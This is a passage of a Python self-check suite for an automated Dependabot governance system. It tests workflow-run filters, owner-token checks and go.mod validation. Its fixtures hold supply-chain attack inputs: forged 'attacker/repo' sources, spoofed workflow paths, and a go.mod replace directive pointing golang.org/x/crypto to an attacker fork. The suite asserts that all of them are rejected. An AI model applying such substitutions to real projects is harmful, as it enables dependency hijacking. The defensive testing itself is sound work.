            'head_repository': {'full_name': REPO},
            'head_branch': 'dependabot/docker/docker/golang-signed',
            'event': 'pull_request',
            'status': 'completed',
            'conclusion': 'success',
        }
        def allowed(run: dict[str, Any]) -> bool:
            result = subprocess.run(
                ['jq', '-e', '--arg', 'repo', REPO, '--arg', 'main', BASE, policy],
                input=json.dumps(run),
                text=True,
                capture_output=True,
                check=False,
            )
            return result.returncode == 0
        assert allowed(canonical), f'canonical {name} workflow_run rejected'
        for conclusion in ('success', 'failure', 'cancelled', 'timed_out', 'action_required'):
            assert allowed(dict(canonical, conclusion=conclusion))
        for event in ('push', 'schedule', 'workflow_dispatch'):
            trusted_main = dict(canonical, event=event, head_branch='main', head_sha=BASE)
            assert allowed(trusted_main)
            assert allowed(dict(trusted_main, conclusion='failure'))
            assert not allowed(dict(trusted_main, head_sha=OLD))
            assert not allowed(dict(trusted_main, head_branch='feature/untrusted'))
            assert not allowed(dict(trusted_main, event='pull_request_target'))
        for bad in (
            {'repository': {'full_name': 'attacker/repo'}},
            {'head_repository': {'full_name': 'attacker/repo'}},
            {'head_repository': None},
            {'name': 'spoofed-ci'},
            {'path': '.github/workflows/fake.yml'},
            {'event': 'push'},
            {'status': 'in_progress'},
            {'conclusion': 'unknown'},
            {'conclusion': 'skipped'},
            {'head_branch': 'feature/untrusted'},
            {'head_branch': ''},
        ):
            mutated = deepcopy(canonical)
            mutated.update(bad)
            assert not allowed(mutated), (
                f'forged {name} source passed canonical privileged filter: {bad}'
            )


def check_workflow_boundary() -> None:
    assert 'ref: ${{ github.event.repository.default_branch }}' in WORKFLOW
    assert 'persist-credentials: false' in WORKFLOW
    assert "github.event_name != 'pull_request' &&" in WORKFLOW
    assert not re.search(r'(?m)^\s*pull_request_target:', WORKFLOW)
    assert 'workflow_run:' in WORKFLOW and 'push:' in WORKFLOW
    assert "github.ref == 'refs/heads/main'" in WORKFLOW
    assert "cron: '7,17,27,37,47,57 * * * *'" in WORKFLOW
    assert 'Authenticate exact-current-main privileged wake' in WORKFLOW
    # A stale, still-authenticated workflow wake must be a no-op, never a
    # privileged reconciliation and never a misleading failure.
    assert 'if [[ "$live_main" != "$GITHUB_SHA" ]]; then' in WORKFLOW
    assert 'echo "trusted=false" >> "$GITHUB_OUTPUT"' in WORKFLOW
    assert 'echo "trusted=true" >> "$GITHUB_OUTPUT"' in WORKFLOW
    assert WORKFLOW.index('echo "trusted=false" >> "$GITHUB_OUTPUT"') < WORKFLOW.index('exit 0')
    assert WORKFLOW.index('echo "trusted=true" >> "$GITHUB_OUTPUT"') < WORKFLOW.index('Checkout trusted default-branch governance code only')
    assert WORKFLOW.count("if: steps.current_main.outputs.trusted == 'true'") == 6
    for protected_step in (
        "Checkout trusted default-branch governance code only",
        "Set up Python",
        "Validate trusted governance and recovery configuration",
        "Reconcile dependency governance",
    ):
        assert (
            f"- name: {protected_step}\n        if: steps.current_main.outputs.trusted == 'true'"
            in WORKFLOW
        )
    assert "if: steps.current_main.outputs.trusted == 'true' && (github.event_name == 'workflow_run'" in WORKFLOW
    assert 'gh api "repos/${GITHUB_REPOSITORY}/actions/runs/${run_id}"' in WORKFLOW
    assert 'github.event.workflow_run.status == \'completed\'' in WORKFLOW
    assert "github.event.workflow_run.head_sha == github.sha" in WORKFLOW
    assert 'github.event.workflow_run.head_repository.full_name == github.repository' in WORKFLOW
    assert WORKFLOW.index('Authenticate exact-current-main privileged wake') < WORKFLOW.index('Checkout trusted default-branch governance code only')
    assert WORKFLOW.index('Checkout trusted default-branch governance code only') < WORKFLOW.index('DEPENDABOT_OWNER_TOKEN:')
    assert "- '.github/scripts/dependency_governance_lib/**'" in WORKFLOW
    assert "- '.github/scripts/dependency_repair.py'" in WORKFLOW
    assert "cron: '7,17,27,37,47,57 * * * *'" in WORKFLOW
    assert 'Apply deterministic dependency repair' in WORKFLOW
    assert "if: steps.current_main.outputs.trusted == 'true' && github.event_name != 'push'" in WORKFLOW
    assert "github.event_name == 'push' || inputs['allow-merge']" in WORKFLOW
    owner_secret = 'DEPENDABOT_OWNER_TOKEN: ${{ secrets.DEPENDABOT_OWNER_TOKEN }}'
    assert WORKFLOW.count(owner_secret) == 2
    repair_block = WORKFLOW[
        WORKFLOW.index('Apply deterministic dependency repair'):
        WORKFLOW.index('Attempt bounded dependency recovery')
    ]
    reconcile_block = WORKFLOW[
        WORKFLOW.index('Reconcile dependency governance'):
    ]
    assert owner_secret in repair_block
    assert owner_secret in reconcile_block
    assert "group: dependency-governance-${{ github.event_name == 'pull_request' && github.event.pull_request.head.ref || 'reconcile' }}" in WORKFLOW



def check_scheduled_owner_credential_readiness() -> None:
    good = OwnerApi(CONFIG["ownerApprovalLogin"], CONFIG["ownerApprovalUserId"])
    assert verify_scheduled_owner_readiness("schedule", good, CONFIG) == {
        "checked": True, "identity": "verified",
    }
    bad = OwnerApi(CONFIG["ownerApprovalLogin"], CONFIG["ownerApprovalUserId"] + 1)
    for api, marker in ((None, "DEPENDABOT_OWNER_TOKEN is required"),
                        (bad, "configured repository owner identity")):
        try:
            verify_scheduled_owner_readiness("schedule", api, CONFIG)
        except GovernanceError as exc:
            assert marker in str(exc)
        else:
            raise AssertionError("idle owner token preflight accepted missing/wrong account")
    with patch.object(good, "get", side_effect=GovernanceError("expired owner token")):
        try:
            verify_scheduled_owner_readiness("schedule", good, CONFIG)
        except GovernanceError as exc:
            assert "expired owner token" in str(exc)
        else:
            raise AssertionError("expired K6 owner token was considered healthy")
    for name in ("push", "workflow_run", "workflow_dispatch", "pull_request"):
        assert verify_scheduled_owner_readiness(name, None, CONFIG) == {"checked": False}



def metadata_recreation_fixture(*, stale: bool = False) -> tuple[Any, Assessment]:
    filename = "docker/security-overrides/go.mod"
    current = NEW if stale else BASE
    proposal = pull()
    signed = commit(meta("golang.org/x/crypto", "0.55.1", "version-update:semver-minor"))
    metadata = gov.parse_dependabot_metadata(signed["commit"]["message"])

    class SourceApi(FakeApi):
        def __init__(self) -> None:
            super().__init__({
                (filename, current): go_model(),
                (filename, HEAD): go_model(x_crypto="0.56.0"),
            })
            self.live = deepcopy(proposal)
            self.main = current
            self.calls: list[str] = []

        def get(self, path: str) -> dict[str, Any]:
            self.calls.append(path)
            if path == "/pulls/17":
                return deepcopy(self.live)
            if path == "/branches/main":
                return {"commit": {"sha": self.main}}
            raise AssertionError(path)

    api = SourceApi()
    files = [{"filename": filename, "status": "modified"}]
    semantic = gov.validate_go_override(api, current, HEAD, files, metadata, CONFIG)
    assert semantic["reasons"] == [
        "golang.org/x/crypto signed dependency-version does not match head go.mod"
    ]
    assessment = Assessment(
        pull=proposal, base_sha=current, head_sha=HEAD, files=files, commits=[signed],
        ecosystem="gomod-security-override",
        provenance=gov.validate_provenance(proposal, [signed], current, CONFIG, REPO, now=NOW),
        metadata=metadata, semantic=semantic,
        qualification={"eligible": False, "reasons": ["pending exact-head CI"], "runs": []},
    )
    return api, assessment


class NativeUpdateOwner(OwnerApi):
    def __init__(self) -> None:
        super().__init__()
        self.now = NOW
        self.requests: list[tuple[str, str, Any, str]] = []
        self.job: dict[str, Any] = {
            "job_id": 901, "update_config_id": 41, "status": "queued",
            "package_ecosystem": "gomod", "directories": ["/docker/security-overrides"],
            "target_branch": "main", "multi_ecosystem_group": None,
            "pull_requests": [], "errors": [],
        }
        self.ambiguous_once = False

    def post(self, path: str, payload: dict[str, Any]) -> dict[str, Any]:
        item = super().post(path, payload)
        item["created_at"] = self.now.isoformat()
        return item

    def patch(self, path: str, payload: dict[str, Any]) -> dict[str, Any]:
        expected = "/issues/comments/"
        assert path.startswith(expected)
        number = int(path[len(expected):])
        item = next(item for item in self.comments if item["id"] == number)
        item["body"] = payload["body"]
        return item

    def request(self, method: str, path: str, payload: Any = None, *, api_version: str) -> dict[str, Any]:
        self.requests.append((method, path, payload, api_version))
        assert api_version == "2026-03-10"
        if method == "POST":
            assert path == "/dependabot/updates"
            assert payload == {
                "package_ecosystem": "gomod", "directory": "/docker/security-overrides",
                "target_branch": "main",
            }
            if self.ambiguous_once:
                self.ambiguous_once = False
                raise GovernanceError("ambiguous native update response")
        else:
            assert method == "GET" and path == "/dependabot/updates/901"
        return deepcopy(self.job)


def check_go_metadata_recreation_lifecycle() -> None:
    lease = timedelta(minutes=CONFIG["nativeRefreshEscalationMinutes"])
    for stale in (False, True):
        api, assessment = metadata_recreation_fixture(stale=stale)
        owner = NativeUpdateOwner()
        assert request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW) == "recreate"
        assert len(owner.comments) == 2 and not owner.requests
        assert owner.comments[1]["body"] == "@dependabot recreate"
        owner.comments[1]["reactions"] = {"+1": 1}
        assert request_go_metadata_recreation(
            api, owner, 17, assessment, CONFIG, observed_at=NOW + lease - timedelta(seconds=1)
        ) == "recreate"
        assert len(owner.comments) == 2 and not owner.requests
        advanced = "5" * 40
        api.files[("docker/security-overrides/go.mod", advanced)] = go_model()
        api.main = advanced
        changed_base = replace(assessment, base_sha=advanced)
        owner.now = NOW + lease
        assert request_go_metadata_recreation(
            api, owner, 17, changed_base, CONFIG, observed_at=owner.now
        ) == "version-update"
        assert len(owner.comments) == 3 and len(owner.requests) == 1
        assert '"jobId": 901' in owner.comments[-1]["body"]
        assert owner.requests[0][0] == "POST"
        assert request_go_metadata_recreation(
            api, owner, 17, changed_base, CONFIG, observed_at=owner.now + timedelta(seconds=1)
        ) == "version-update"
        assert [request[0] for request in owner.requests] == ["POST", "GET"]
        assert len(owner.comments) == 3 and not owner.reviews
        try:
            request_go_metadata_recreation(api, owner, 17, changed_base, CONFIG, observed_at=NOW + 2 * lease)
        except GovernanceError as exc:
            assert "observation lease" in str(exc)
        else:
            raise AssertionError("queued native update was considered progressing forever")
        assert len(owner.comments) == 3


def check_go_metadata_recreation_refuses_untrusted_or_mixed_changes() -> None:
    mutations = [
        lambda a: a.commits[0]["commit"]["verification"].update(verified=False),
        lambda a: a.pull["user"].update(id=1),
        lambda a: a.pull["head"]["repo"].update(full_name="attacker/fork"),
        lambda a: a.pull.update(labels=[{"name": "manual-review"}]),
        lambda a: a.pull.update(state="closed"),
        lambda a: a.files.append({"filename": "README.md", "status": "modified"}),
        lambda a: a.files[0].update(status="removed"),
        lambda a: a.commits.append(deepcopy(a.commits[0])),
    ]
    for mutate in mutations:
        api, assessment = metadata_recreation_fixture()
        mutate(assessment)
        owner = OwnerApi()
        assert request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW) is None
        assert not owner.comments and not owner.reviews
    for version in ("0.54.0", "1.56.0", "0.56.0-beta.1"):
        api, assessment = metadata_recreation_fixture()
        api.files[("docker/security-overrides/go.mod", HEAD)] = go_model(x_crypto=version)
        owner = OwnerApi()
        assert request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW) is None
        assert not owner.comments
    api, assessment = metadata_recreation_fixture()
    api.files[("docker/security-overrides/go.mod", HEAD)] += "\nreplace golang.org/x/crypto => attacker/fork v0.56.0\n"
    owner = OwnerApi()
    assert request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW) is None
    assert not owner.comments
    # The source's signed metadata, not a fabricated assessment reason, is authoritative.
    api, assessment = metadata_recreation_fixture()
    assessment.commits[0]["commit"]["message"] = commit(meta(
        "golang.org/x/crypto", "0.56.0", "version-update:semver-minor"
    ))["commit"]["message"]
    assert request_go_metadata_recreation(api, OwnerApi(), 17, assessment, CONFIG, observed_at=NOW) is None


def check_go_metadata_recreation_refuses_identity_and_races() -> None:
    for owner in (None, OwnerApi("github-actions[bot]", 41898282)):
        api, assessment = metadata_recreation_fixture()
        try:
            request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
        except GovernanceError:
            pass
        else:
            raise AssertionError("metadata recreation accepted an untrusted owner")
    for field in ("head", "main", "closed", "label"):
        api, assessment = metadata_recreation_fixture()
        if field == "head":
            api.live["head"]["sha"] = NEW
        elif field == "main":
            api.main = NEW
        elif field == "closed":
            api.live["state"] = "closed"
        else:
            api.live["labels"] = [{"name": "manual-review"}]
        owner = OwnerApi()
        try:
            request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
        except GovernanceError as exc:
            assert "changed before native metadata" in str(exc)
        else:
            raise AssertionError("metadata recreation ignored live source/main race")
        assert not owner.comments and not owner.reviews


def check_go_metadata_recreation_resumes_interrupted_command() -> None:
    api, assessment = metadata_recreation_fixture()

    class InterruptedOwner(OwnerApi):
        fail_once = True
        def post(self, path: str, payload: dict[str, Any]) -> dict[str, Any]:
            if payload.get("body") == "@dependabot recreate" and self.fail_once:
                self.fail_once = False
                raise GovernanceError("injected executable command interruption")
            return super().post(path, payload)

    owner = InterruptedOwner()
    try:
        request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
    except GovernanceError as exc:
        assert "interruption" in str(exc)
    else:
        raise AssertionError("injected interruption did not surface")
    assert len(owner.comments) == 1
    assert request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW) == "recreate"
    owner.comments[1]["created_at"] = NOW.isoformat()
    assert len(owner.comments) == 2
    assert request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW) == "recreate"
    assert len(owner.comments) == 2 and not owner.reviews


def check_go_metadata_recreation_history_and_clock_boundaries() -> None:
    for variant in ("receipt", "command", "other-head", "invalid-clock", "future-clock", "naive-clock"):
        api, assessment = metadata_recreation_fixture()
        owner = OwnerApi()
        request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
        owner.comments[1]["created_at"] = NOW.isoformat()
        if variant == "receipt":
            owner.comments.append(dict(owner.comments[0], id=3))
        elif variant == "command":
            owner.comments.append(dict(owner.comments[1], id=3))
        elif variant == "other-head":
            owner.comments.insert(1, {
                "id": 2, "user": dict(owner.identity),
                "body": "<!-- dependency-owner-metadata-refresh:v1:" + NEW + " -->",
            })
            owner.comments[-1]["id"] = 3
        else:
            owner.comments[1]["created_at"] = {
                "invalid-clock": "invalid",
                "future-clock": (NOW + timedelta(minutes=1)).isoformat(),
                "naive-clock": NOW.replace(tzinfo=None).isoformat(),
            }[variant]
        count = len(owner.comments)
        try:
            request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
        except GovernanceError:
            pass
        else:
            raise AssertionError("ambiguous/unattributed metadata history accepted: " + variant)
        assert len(owner.comments) == count and not owner.reviews
    api, assessment = metadata_recreation_fixture()
    owner = OwnerApi()
    request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
    for item in owner.comments:
        item["performed_via_github_app"] = {"id": 15368}
    request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
    assert len(owner.comments) == 4, "app-attributed owner impersonation must not suppress real command"


def check_go_metadata_recreation_failures_are_visible_and_not_merge_authority() -> None:
    api, assessment = metadata_recreation_fixture()
    with (
        patch("dependency_governance_lib.reconcile.fetch_assessment", return_value=assessment),
        patch("dependency_governance_lib.reconcile.request_go_metadata_recreation",
              side_effect=GovernanceError("native metadata recreation exhausted")),
        patch("dependency_governance_lib.reconcile.upsert_status_comment") as status,
        patch("dependency_governance_lib.reconcile.merge_exact_head") as merge,
    ):
        try:
            reconcile_one(api, OwnerApi(), 17, CONFIG, True)
        except GovernanceError:
            pass
        else:
            raise AssertionError("metadata exhaustion failed to fail reconciliation")
        assert "native recovery failed closed" in status.call_args.args[2]
        assert "metadata recreation exhausted" in status.call_args.args[2]
        merge.assert_not_called()
    bad = owner_assessment(stale=True)
    bad.provenance["reasons"].append("Dependabot commit signature is not verified")
    owner = OwnerApi()
    assert request_dependabot_refresh(owner, 17, bad, CONFIG, observed_at=NOW) is None
    assert not owner.comments



def check_native_update_publication_receipt_recovery_and_bounds() -> None:
    lease = timedelta(minutes=CONFIG["nativeRefreshEscalationMinutes"])
    for elapsed, accepted in ((timedelta(seconds=29), True), (timedelta(seconds=30), False)):
        api, assessment = metadata_recreation_fixture()
        owner = NativeUpdateOwner()
        request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
        owner.now = NOW + lease
        owner.ambiguous_once = True
        try:
            request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=owner.now)
        except GovernanceError as exc:
            assert "ambiguous native" in str(exc)
        else:
            raise AssertionError("ambiguous POST did not surface")
        assert len(owner.comments) == 3 and len(owner.requests) == 1
        try:
            request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=owner.now + elapsed)
        except GovernanceError as exc:
            assert not accepted and "uncertain outside" in str(exc)
        else:
            assert accepted
        assert len(owner.requests) == (2 if accepted else 1)
        assert len(owner.comments) == 3 and not owner.reviews


def check_native_update_subject_status_and_receipts_are_fail_closed() -> None:
    lease = timedelta(minutes=CONFIG["nativeRefreshEscalationMinutes"])
    for mutation in (
        {"job_id": True}, {"update_config_id": 0}, {"package_ecosystem": "npm"},
        {"directories": ["/other"]}, {"directories": ["/docker/security-overrides", "/other"]},
        {"target_branch": "feature"}, {"multi_ecosystem_group": "unknown"},
        {"status": "unknown"}, {"errors": None}, {"pull_requests": None},
    ):
        api, assessment = metadata_recreation_fixture()
        owner = NativeUpdateOwner()
        request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
        owner.now = NOW + lease
        owner.job.update(mutation)
        try:
            request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=owner.now)
        except GovernanceError as exc:
            assert "identity/subject" in str(exc)
        else:
            raise AssertionError("invalid native update response accepted: " + str(mutation))
        assert len(owner.requests) == 1 and not owner.reviews
    for mutation, message in (
        ({"status": "failed"}, "job failed"),
        ({"errors": [{"code": "dependency_file_not_found"}]}, "job failed"),
        ({"status": "completed"}, "without replacing"),
    ):
        api, assessment = metadata_recreation_fixture()
        owner = NativeUpdateOwner()
        request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
        owner.now = NOW + lease
        request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=owner.now)
        owner.job.update(mutation)
        try:
            request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=owner.now + timedelta(seconds=1))
        except GovernanceError as exc:
            assert message in str(exc)
        else:
            raise AssertionError("native job did not progress but recovery claimed success")
        assert [request[0] for request in owner.requests] == ["POST", "GET"]

    for mutation in ("duplicate", "wrong-head", "wrong-request", "invalid-id", "unknown-state", "mixed-intent"):
        api, assessment = metadata_recreation_fixture()
        owner = NativeUpdateOwner()
        request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=NOW)
        owner.now = NOW + lease
        request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=owner.now)
        if mutation == "duplicate":
            owner.comments.append(dict(owner.comments[-1], id=4))
        else:
            lines = owner.comments[-1]["body"].splitlines()
            record = json.loads(lines[1])
            if mutation == "wrong-head":
                record["head"] = NEW
            elif mutation == "wrong-request":
                record["request"]["directory"] = "/other"
            elif mutation == "invalid-id":
                record["jobId"] = "../other"
            elif mutation == "unknown-state":
                record["state"] = "complete"
            else:
                record["state"] = "intent"
            owner.comments[-1]["body"] = lines[0] + "\n" + json.dumps(record, sort_keys=True) + "\nNative receipt."
        count = len(owner.requests)
        try:
            request_go_metadata_recreation(api, owner, 17, assessment, CONFIG, observed_at=owner.now + timedelta(seconds=1))
        except GovernanceError:
            pass
        else:
            raise AssertionError("tampered native job receipt accepted: " + mutation)
        assert len(owner.requests) == count and not owner.reviews


def check_native_api_version_is_explicit_and_legacy_requests_unchanged() -> None:
    versions: list[str] = []
    class Response:
        def __enter__(self) -> Any:
            return self
        def __exit__(self, *args: Any) -> None:
            pass
        def read(self) -> bytes:
            return b'{}'
    def opening(request: Any, timeout: int) -> Response:
        assert timeout == 30
        versions.append(dict((key.lower(), value) for key, value in request.header_items())["x-github-api-version"])
        return Response()
    with patch("urllib.request.urlopen", side_effect=opening):
        client = GitHubApi("fixture-token", REPO, 2)
        client.get("/pulls/17")
        client.request("POST", "/dependabot/updates", {"package_ecosystem": "gomod"},
                       api_version="2026-03-10")
    assert versions == ["2022-11-28", "2026-03-10"]



def check_signed_go_manifest_authority_accepts_only_bounded_direct_lag() -> None:
    path = "docker/security-overrides/go.mod"
    cases = [
        ("0.56.0", "0.55.0", "version-update:semver-minor"),
        ("0.57.0", "0.56.0", "version-update:semver-minor"),
        ("0.55.2", "0.55.1", "version-update:semver-patch"),
        ("0.55.2", "0.55.0", "security-update:semver-patch"),
    ]
    for selected, summary, update_type in cases:
        api = FakeApi({(path, BASE): go_model(), (path, HEAD): go_model(x_crypto=selected)})
        metadata = go_metadata(("golang.org/x/crypto", summary, update_type))
        strict = gov.validate_go_override(api, BASE, HEAD, [{"filename": path}], metadata, CONFIG)
        assert not strict["eligible"], "strict diagnostic utility must retain exact equality"
        actual = validate_semantics(api, "gomod-security-override", BASE, HEAD,
                                    [{"filename": path}], metadata, CONFIG)
        assert actual["eligible"], actual["reasons"]
        assert actual["changes"] == [{
            "dependency": "golang.org/x/crypto", "from": "v0.55.0", "to": "v" + selected,
            "signedVersion": summary, "metadataLagAccepted": True,
            "versionAuthority": "verified-signed-manifest",
        }]


def check_signed_go_manifest_authority_refuses_changed_risk_and_unbounded_claims() -> None:
    path = "docker/security-overrides/go.mod"
    cases = [
        ("0.56.0", "0.54.9", "version-update:semver-minor"),
        ("0.56.0", "0.57.0", "version-update:semver-minor"),
        ("0.56.0", "1.0.0", "version-update:semver-minor"),
        ("0.56.0", "invalid", "version-update:semver-minor"),
        ("0.56.0", "0.55.1-rc.1", "version-update:semver-minor"),
        ("1.0.0", "0.56.0", "version-update:semver-minor"),
        ("0.54.0", "0.53.0", "version-update:semver-minor"),
        ("0.56.0-rc.1", "0.55.1", "version-update:semver-minor"),
        ("0.56.0", "0.55.1", "version-update:semver-patch"),
        ("0.55.2", "0.55.1", "version-update:semver-minor"),
        ("0.56.0", "0.55.1", "version-update:semver-major"),
        ("0.56.0", "0.55.1", "unknown"),
    ]
    for selected, summary, update_type in cases:
        api = FakeApi({(path, BASE): go_model(), (path, HEAD): go_model(x_crypto=selected)})
        actual = validate_semantics(
            api, "gomod-security-override", BASE, HEAD, [{"filename": path}],
            go_metadata(("golang.org/x/crypto", summary, update_type)), CONFIG,
        )
        assert not actual["eligible"], (selected, summary, update_type)
    for mutation in ("direct-set", "replace", "module", "go-version", "indirect-downgrade",
                     "unexpected-file", "wrong-name", "wrong-type", "duplicate-name", "sum-content"):
        api = FakeApi({(path, BASE): go_model(), (path, HEAD): go_model(x_crypto="0.56.0")})
        files = [{"filename": path}]
        metadata = go_metadata(("golang.org/x/crypto", "0.55.1", "version-update:semver-minor"))
        if mutation == "direct-set":
            api.files[(path, HEAD)] += "require example.invalid/other v1.0.0\n"
        elif mutation == "replace":
            api.files[(path, HEAD)] += "replace golang.org/x/crypto => attacker/fork v0.56.0\n"
        elif mutation == "module":
            api.files[(path, HEAD)] = api.files[(path, HEAD)].replace("module github.com", "module attacker.invalid")
        elif mutation == "go-version":
            api.files[(path, HEAD)] = api.files[(path, HEAD)].replace("go 1.26.0", "go 1.27.0")
        elif mutation == "indirect-downgrade":
            api.files[(path, HEAD)] = go_model(x_crypto="0.56.0", indirect="0.47.0")
        elif mutation == "unexpected-file":
            files.append({"filename": ".github/workflows/security.yml"})
        elif mutation == "wrong-name":
            metadata[0]["name"] = "example.invalid/other"
        elif mutation == "wrong-type":
            metadata[0]["dependencyType"] = "indirect:production"
        elif mutation == "duplicate-name":
            metadata.append(dict(metadata[0]))
        else:
            files.append({"filename": "docker/security-overrides/go.sum"})
            api.files[("docker/security-overrides/go.sum", HEAD)] = "not a module checksum\n"
        result = validate_semantics(api, "gomod-security-override", BASE, HEAD, files, metadata, CONFIG)
        assert not result["eligible"], mutation

    # Indirect-only updates retain exact version-summary equality.
    api = FakeApi({(path, BASE): go_model(), (path, HEAD): go_model(indirect="0.50.0")})
    indirect = [{
        "name": "golang.org/x/sys", "version": "0.49.0",
        "dependencyType": "indirect:production", "updateType": "version-update:semver-minor",
    }]
    assert not validate_semantics(api, "gomod-security-override", BASE, HEAD,
                                  [{"filename": path}], indirect, CONFIG)["eligible"]


def check_manifest_lag_never_replaces_signed_provenance_or_required_checks() -> None:
    path = "docker/security-overrides/go.mod"
    api = FakeApi({(path, BASE): go_model(), (path, HEAD): go_model(x_crypto="0.56.0")})
    metadata = go_metadata(("golang.org/x/crypto", "0.55.1", "version-update:semver-minor"))
    semantic = validate_semantics(api, "gomod-security-override", BASE, HEAD,
                                  [{"filename": path}], metadata, CONFIG)
    assert semantic["eligible"]
    for mutation in ("unsigned", "imposter", "stale", "manual", "fork", "pending", "failed"):
        candidate = pull()
        signed = commit(meta("golang.org/x/crypto", "0.55.1", "version-update:semver-minor"))
        qualification = {"eligible": True, "reasons": [], "runs": []}
        if mutation == "unsigned":
            signed["commit"]["verification"]["verified"] = False
        elif mutation == "imposter":
            candidate["user"]["id"] = 1
        elif mutation == "stale":
            signed["parents"] = [{"sha": OLD}]
        elif mutation == "manual":
            candidate["labels"] = [{"name": "manual-review"}]
        elif mutation == "fork":
            candidate["head"]["repo"]["full_name"] = "attacker/fork"
        else:
            qualification = {"eligible": False, "reasons": [mutation], "runs": []}
        provenance = gov.validate_provenance(candidate, [signed], BASE, CONFIG, REPO, now=NOW)
        assessed = Assessment(
            pull=candidate, base_sha=BASE, head_sha=HEAD, files=[{"filename": path}],
            commits=[signed], ecosystem="gomod-security-override", provenance=provenance,
            metadata=metadata, semantic=semantic, qualification=qualification,
        )
        assert not assessed.eligible, mutation


def check_manifest_lag_is_visible_and_does_not_trigger_recreation_loop() -> None:
    api, assessment = metadata_recreation_fixture()
    semantic = validate_semantics(
        api, "gomod-security-override", assessment.base_sha, assessment.head_sha,
        assessment.files, assessment.metadata, CONFIG,
    )
    assert semantic["eligible"]
    assessed = replace(assessment, semantic=semantic)
    rendered = render_status(assessed, "awaiting exact-head qualification")
    assert "signed manifest authority" in rendered
    assert "stale signed summary:" in rendered and "0.55.1" in rendered and "v0.56.0" in rendered
    # Even pending qualification must not repeatedly recreate an already proven
    # version-only manifest; later checks, not metadata rewriting, are required.
    assert request_go_metadata_recreation(api, None, 17, assessed, CONFIG, observed_at=NOW) is None
    assert not assessed.eligible



def check_stale_proven_go_manifest_uses_native_job_without_comment_loop() -> None:
    api, assessment = metadata_recreation_fixture(stale=True)
    production = validate_semantics(
        api, assessment.ecosystem, assessment.base_sha, assessment.head_sha,
        assessment.files, assessment.metadata, CONFIG,
    )
    assert production["eligible"]
    assessed = replace(assessment, semantic=production)
    owner = NativeUpdateOwner()
    assert request_go_metadata_recreation(api, owner, 17, assessed, CONFIG, observed_at=NOW) == "version-update"
    assert len(owner.comments) == 1
    assert owner.comments[0]["body"].startswith("<!-- dependency-owner-native-update:")
    assert "@dependabot recreate" not in owner.comments[0]["body"]
    assert [request[0] for request in owner.requests] == ["POST"]
    request_go_metadata_recreation(api, owner, 17, assessed, CONFIG, observed_at=NOW + timedelta(seconds=1))
    assert len(owner.comments) == 1
    assert [request[0] for request in owner.requests] == ["POST", "GET"]

    # A fabricated semantic label cannot authorize an unproven manifest.
    api, assessment = metadata_recreation_fixture(stale=True)
    api.files[("docker/security-overrides/go.mod", HEAD)] += (
        "replace golang.org/x/crypto => attacker/fork v0.56.0\n"
    )
    assessed = replace(assessment, semantic={"eligible": True, "reasons": [], "changes": []})
    owner = NativeUpdateOwner()
    assert request_go_metadata_recreation(api, owner, 17, assessed, CONFIG, observed_at=NOW) is None
    assert not owner.requests and not owner.comments and not owner.reviews


CHECKS=[
    check_config,check_parsers,check_metadata,check_classification,check_provenance,
    check_signed_go_manifest_authority_accepts_only_bounded_direct_lag,
    check_signed_go_manifest_authority_refuses_changed_risk_and_unbounded_claims,
    check_manifest_lag_never_replaces_signed_provenance_or_required_checks,
    check_manifest_lag_is_visible_and_does_not_trigger_recreation_loop,
    check_stale_proven_go_manifest_uses_native_job_without_comment_loop,
    check_spoofing,check_go_patch,check_grpc_security_patch,check_go_refusal,check_current_go_override_update,
    check_owner_identity_review_and_refresh,check_action_patch,check_action_refusal,check_docker_semantics,check_run_identity,check_qualification,
    check_targets,check_safe_github_get_retries,check_authenticated_workflow_run_filter,check_workflow_boundary,
    check_scheduled_owner_credential_readiness,
    check_go_metadata_recreation_lifecycle,
    check_native_update_publication_receipt_recovery_and_bounds,
    check_native_update_subject_status_and_receipts_are_fail_closed,
    check_native_api_version_is_explicit_and_legacy_requests_unchanged,
    check_go_metadata_recreation_refuses_untrusted_or_mixed_changes,
    check_go_metadata_recreation_refuses_identity_and_races,
    check_go_metadata_recreation_resumes_interrupted_command,
    check_go_metadata_recreation_history_and_clock_boundaries,
    check_go_metadata_recreation_failures_are_visible_and_not_merge_authority,
]
if __name__ == '__main__':
    for check in CHECKS: check()
    print(f'dependency governance self-check: {len(CHECKS)} checks passed')
